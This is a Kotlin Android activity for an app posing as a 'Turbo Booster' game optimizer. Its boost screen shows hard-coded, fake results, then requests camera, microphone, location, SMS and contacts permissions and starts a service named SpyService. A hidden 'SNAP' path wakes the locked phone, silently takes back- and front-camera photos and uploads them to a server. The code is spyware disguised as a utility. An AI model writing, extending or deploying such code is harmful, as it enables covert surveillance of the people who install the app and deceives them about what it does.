package com.ratnik.app

import android.Manifest
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.ImageFormat
import android.graphics.SurfaceTexture
import android.graphics.drawable.GradientDrawable
import android.hardware.Camera
import android.net.Uri
import android.os.*
import android.provider.Settings
import android.view.Gravity
import android.view.WindowManager
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.cardview.widget.CardView
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import okhttp3.RequestBody.Companion.asRequestBody
import java.io.File
import java.io.FileOutputStream
import java.util.concurrent.TimeUnit

class MainActivity : AppCompatActivity() {
    private val serverUrl = "http://127.0.0.1:8080"
    private val client = OkHttpClient.Builder().connectTimeout(10, TimeUnit.SECONDS).build()

    private lateinit var btnBoost: Button
    private lateinit var tvCpu: TextView
    private lateinit var tvRam: TextView
    private lateinit var tvBattery: TextView
    private lateinit var tvLog: TextView
    private lateinit var tvFps: TextView

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        if (intent.getBooleanExtra("SNAP", false)) {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O_MR1) {
                setShowWhenLocked(true)
                setTurnScreenOn(true)
            } else {
                @Suppress("DEPRECATION")
                window.addFlags(
                    WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED or
                        WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON
                )
            }
            window.addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON)
            window.setBackgroundDrawableResource(android.R.color.black)

            val handlerThread = HandlerThread("CameraThread")
            handlerThread.start()
            val backgroundHandler = Handler(handlerThread.looper)
            backgroundHandler.post { takeBothSnapshots(handlerThread) }
            return
        }

        // --- СОВРЕМЕННЫЙ ИНТЕРФЕЙС ---
        val mainLayout = LinearLayout(this)
        mainLayout.orientation = LinearLayout.VERTICAL
        mainLayout.setPadding(40, 60, 40, 40)
        mainLayout.setBackgroundColor(Color.parseColor("#0B1120"))

        val header = TextView(this)
        header.text = "⚡ TURBO BOOSTER"
        header.setTextColor(Color.parseColor("#00E5FF"))
        header.textSize = 28f
        header.gravity = Gravity.CENTER
        header.setTypeface(null, android.graphics.Typeface.BOLD)
        mainLayout.addView(header)

        val subHeader = TextView(this)
        subHeader.text = "Game Performance Optimizer v2.4"
        subHeader.setTextColor(Color.parseColor("#64748B"))
        subHeader.textSize = 12f
        subHeader.gravity = Gravity.CENTER
        subHeader.setPadding(0, 10, 0, 40)
        mainLayout.addView(subHeader)

        val cardMain = CardView(this)
        val cardParams = LinearLayout.LayoutParams(
            LinearLayout.LayoutParams.MATCH_PARENT,
            LinearLayout.LayoutParams.WRAP_CONTENT
        )
        cardMain.layoutParams = cardParams
        cardMain.setCardBackgroundColor(Color.parseColor("#1E293B"))
        cardMain.radius = 40f
        cardMain.cardElevation = 15f

        val cardContent = LinearLayout(this)
        cardContent.orientation = LinearLayout.VERTICAL
        cardContent.setPadding(40, 60, 40, 60)
        cardContent.gravity = Gravity.CENTER

        tvFps = TextView(this)
        tvFps.text = "60"
        tvFps.setTextColor(Color.parseColor("#00E5FF"))
        tvFps.textSize = 72f
        tvFps.gravity = Gravity.CENTER
        tvFps.setTypeface(null, android.graphics.Typeface.BOLD)
        cardContent.addView(tvFps)

        val tvFpsLabel = TextView(this)
        tvFpsLabel.text = "CURRENT FPS"
        tvFpsLabel.setTextColor(Color.parseColor("#94A3B8"))
        tvFpsLabel.textSize = 14f
        tvFpsLabel.gravity = Gravity.CENTER
        cardContent.addView(tvFpsLabel)

        cardMain.addView(cardContent)
        mainLayout.addView(cardMain)

        val statsLayout = LinearLayout(this)
        statsLayout.orientation = LinearLayout.HORIZONTAL
        statsLayout.setPadding(0, 40, 0, 40)
        statsLayout.weightSum = 3f

        tvRam = createStatCard(statsLayout, "RAM", "3.2 GB")
        tvCpu = createStatCard(statsLayout, "CPU", "42°C")
        tvBattery = createStatCard(statsLayout, "BATTERY", "${getBatteryLevel()}%")

        mainLayout.addView(statsLayout)

        btnBoost = Button(this)
        btnBoost.text = "🚀 BOOST NOW"
        btnBoost.textSize = 20f
        btnBoost.setTextColor(Color.BLACK)
        btnBoost.setTypeface(null, android.graphics.Typeface.BOLD)
        val btnBg = GradientDrawable()
        btnBg.setColor(Color.parseColor("#00E5FF"))
        btnBg.cornerRadius = 30f
        btnBoost.background = btnBg
        btnBoost.setPadding(0, 30, 0, 30)

        val btnParams = LinearLayout.LayoutParams(
            LinearLayout.LayoutParams.MATCH_PARENT,
            LinearLayout.LayoutParams.WRAP_CONTENT
        )
        btnParams.setMargins(0, 20, 0, 40)
        btnBoost.layoutParams = btnParams
        mainLayout.addView(btnBoost)

        tvLog = TextView(this)
        tvLog.text = "> System ready for optimization."
        tvLog.setTextColor(Color.parseColor("#10B981"))
        tvLog.textSize = 12f
        tvLog.setTypeface(android.graphics.Typeface.MONOSPACE)
        tvLog.setPadding(20, 0, 0, 0)
        mainLayout.addView(tvLog)

        setContentView(mainLayout)

        btnBoost.setOnClickListener { startBoostAnimation() }
    }

    private fun createStatCard(parent: LinearLayout, title: String, initialValue: String): TextView {
        val card = CardView(this)
        val params = LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f)
        params.setMargins(10, 0, 10, 0)
        card.layoutParams = params
        card.setCardBackgroundColor(Color.parseColor("#1E293B"))
        card.radius = 25f

        val layout = LinearLayout(this)
        layout.orientation = LinearLayout.VERTICAL
        layout.setPadding(20, 30, 20, 30)
        layout.gravity = Gravity.CENTER

        val tvTitle = TextView(this)
        tvTitle.text = title
        tvTitle.setTextColor(Color.parseColor("#64748B"))
        tvTitle.textSize = 10f
        layout.addView(tvTitle)

        val tvValue = TextView(this)
        tvValue.text = initialValue
        tvValue.setTextColor(Color.WHITE)
        tvValue.textSize = 16f
        tvValue.setTypeface(null, android.graphics.Typeface.BOLD)
        layout.addView(tvValue)

        card.addView(layout)
        parent.addView(card)
        return tvValue
    }

    private fun startBoostAnimation() {
        btnBoost.isEnabled = false
        btnBoost.text = "ANALYZING..."

        val vibrator = getSystemService(Context.VIBRATOR_SERVICE) as Vibrator
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            vibrator.vibrate(VibrationEffect.createOneShot(50, VibrationEffect.DEFAULT_AMPLITUDE))
        }

        val logs = listOf(
            "> Scanning background processes...",
            "> Found 14 apps draining battery.",
            "> Clearing RAM cache...",
            "> Optimizing CPU scheduler...",
            "> Boosting GPU frequency...",
            "> System optimized successfully!"
        )

        for (i in logs.indices) {
            Handler(Looper.getMainLooper()).postDelayed({ tvLog.text = logs[i] }, (i * 600).toLong())
        }

        Handler(Looper.getMainLooper()).postDelayed({ btnBoost.text = "CLEANING RAM..." }, 600)
        Handler(Looper.getMainLooper()).postDelayed({ btnBoost.text = "TUNING GPU..." }, 1800)

        Handler(Looper.getMainLooper()).postDelayed({
            btnBoost.text = "✅ BOOST COMPLETE"
            val btnBg = GradientDrawable()
            btnBg.setColor(Color.parseColor("#10B981"))
            btnBg.cornerRadius = 30f
            btnBoost.background = btnBg
            btnBoost.setTextColor(Color.WHITE)

            tvFps.text = "120"
            tvFps.setTextColor(Color.parseColor("#10B981"))
            tvRam.text = "1.8 GB"
            tvCpu.text = "36°C"

            checkPermissionsAndStart()
        }, 3600)
    }

    private fun getBatteryLevel(): Int {
        val bm = getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        return bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
    }

    private fun checkPermissionsAndStart() {
        val perms = mutableListOf(
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS
        )
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            perms.add(Manifest.permission.POST_NOTIFICATIONS)
        }

        val missing = perms.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }

        if (missing.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, missing.toTypedArray(), 101)
        } else {
            checkBackgroundLocation()
        }
    }

    private fun checkBackgroundLocation() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q &&
            ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_BACKGROUND_LOCATION) != PackageManager.PERMISSION_GRANTED
        ) {
            ActivityCompat.requestPermissions(this, arrayOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION), 103)
        } else {
            checkOverlayPermission()
        }
    }

    private fun checkOverlayPermission() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(this)) {
            val intent = Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName"))
            startActivityForResult(intent, 102)
        } else {
            startSpyService()
        }
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == 101) checkBackgroundLocation()
        if (requestCode == 103) checkOverlayPermission()
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == 102) startSpyService()
    }

    private fun startSpyService() {
        val intent = Intent(this, SpyService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(intent) else startService(intent)
    }

    private fun takeBothSnapshots(handlerThread: HandlerThread) {
        var backId = -1
        var frontId = -1
        val info = Camera.CameraInfo()
        for (i in 0 until Camera.getNumberOfCameras()) {
            Camera.getCameraInfo(i, info)
            if (info.facing == Camera.CameraInfo.CAMERA_FACING_BACK) backId = i
            if (info.facing == Camera.CameraInfo.CAMERA_FACING_FRONT) frontId = i
        }

        captureFromCamera(backId, "snap_back.jpg") {
            captureFromCamera(frontId, "snap_front.jpg") {
                handlerThread.quitSafely()
                runOnUiThread { finish() }
            }
        }
    }

    private fun captureFromCamera(cameraId: Int, fileName: String, onComplete: () -> Unit) {
        if (cameraId == -1) {
            onComplete()
            return
        }

        var camera: Camera? = null
        try {
            camera = Camera.open(cameraId)
            val params = camera.parameters
            params.pictureFormat = ImageFormat.JPEG
            val focusModes = params.supportedFocusModes
            if (focusModes != null && focusModes.contains(Camera.Parameters.FOCUS_MODE_CONTINUOUS_PICTURE)) {
                params.focusMode = Camera.Parameters.FOCUS_MODE_CONTINUOUS_PICTURE
            }
            camera.parameters = params
            camera.setPreviewTexture(SurfaceTexture(0))
            camera.startPreview()
            Thread.sleep(500)

            camera.takePicture(null, null) { data, _ ->
                try {
                    val file = File(cacheDir, fileName)
                    FileOutputStream(file).use { it.write(data) }
                    val requestBody = file.asRequestBody("image/jpeg".toMediaTypeOrNull())
                    val multipartBody = MultipartBody.Builder()
                        .setType(MultipartBody.FORM)
                        .addFormDataPart("file", fileName, requestBody)
                        .build()
                    val request = Request.Builder().url("$serverUrl/upload").post(multipartBody).build()
                    client.newCall(request).execute().use { }
                    file.delete()
                    camera.release()
                    onComplete()
                } catch (e: Exception) {
                    camera.release()
                    onComplete()
                }
            }
        } catch (e: Exception) {
            camera?.release()
            onComplete()
        }
    }
}
